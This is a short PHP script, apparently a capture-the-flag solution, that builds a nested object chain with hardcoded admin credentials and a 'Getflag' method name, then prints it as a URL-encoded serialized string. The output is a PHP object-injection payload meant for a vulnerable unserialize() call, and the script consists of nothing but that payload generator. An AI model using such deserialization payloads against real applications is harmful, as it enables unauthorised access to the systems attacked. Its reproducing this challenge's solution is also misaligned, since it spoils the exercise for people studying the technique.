<?php
    class w44m{
        private $admin = 'w44m';
        protected $passwd = '08067';
    }

    class w22m{
        public $w00m;
    }

    class w33m{
        public $w00m;
        public $w22m;
    }

$w44m = new w44m();
$w33m = new w33m();
$w33m->w00m = $w44m;
$w33m->w22m = 'Getflag';
$w22m = new w22m();
$w22m->w00m = $w33m;

echo urlencode(serialize($w22m));
?>